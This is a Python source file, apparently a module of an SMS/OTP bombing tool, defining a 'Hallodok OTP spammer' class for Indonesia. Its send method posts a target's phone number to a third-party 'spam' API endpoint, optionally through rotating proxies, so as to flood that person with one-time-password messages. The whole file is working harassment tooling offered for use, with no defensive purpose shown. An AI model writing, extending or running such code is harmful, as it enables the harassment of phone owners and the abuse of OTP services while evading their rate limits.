"""
Hallodok OTP spammer (Indonesia).
Refactored from original src/alodok.py.
"""
import requests
from src.base import BaseSpammer


class AlodokSpammer(BaseSpammer):
    name = "Hallodok"
    country = "ID"

    _URL = "https://nuubi.herokuapp.com/api/spam/alodok"

    def send(self, phone: str) -> bool:
        try:
            proxies = None
            if self.proxy:
                p = self.proxy.get_proxy()
                if p:
                    proxies = {"http": p, "https": p}
            r = requests.post(self._URL, data={"number": phone}, proxies=proxies, timeout=10)
            return r.json().get("status") == "ok"
        except Exception:
            return False
